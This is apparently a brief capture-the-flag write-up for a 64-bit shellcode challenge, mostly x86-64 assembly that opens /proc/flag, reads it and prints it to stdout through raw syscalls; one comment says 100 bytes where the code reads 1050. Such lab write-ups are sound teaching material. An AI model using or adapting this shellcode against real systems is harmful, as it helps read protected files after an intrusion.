## Description
Same exact logic as the shellcode32, except the syscall numbers are different and slightly different syntax. 
## Exploit

```
#include <sys/syscall.h>

#define STRING  "/proc/flag"
#define STRLEN  10

.intel_syntax noprefix

.globl main
.type  main, @function

main:
    call getflag
    .string STRING

getflag:
    pop rdi                 /* rdi = pointer to "/proc/flag" */

    /* open("/proc/flag", O_RDONLY, 0) */
    mov rax, 2              /* sys_open */
    xor rsi, rsi            /* flags = O_RDONLY */
    xor rdx, rdx            /* mode = 0 */
    syscall                 /* rax = fd */

    /* read(fd, buf, 100) */
    mov rdi, rax            /* fd */
    mov rax, 0              /* sys_read */
    sub rsp, 1050
    mov rsi, rsp            /* buf */
    mov rdx, 1050
    syscall
    mov rdx, rax            /* save bytes_read */

    /* write(1, buf, bytes_read) */
    mov rax, 1              /* sys_write */
    mov rdi, 1              /* fd = stdout */
    /* rsi = buf */
    syscall

    /* exit(0) */
    mov rax, 60             /* sys_exit */
    xor rdi, rdi
    syscall

```
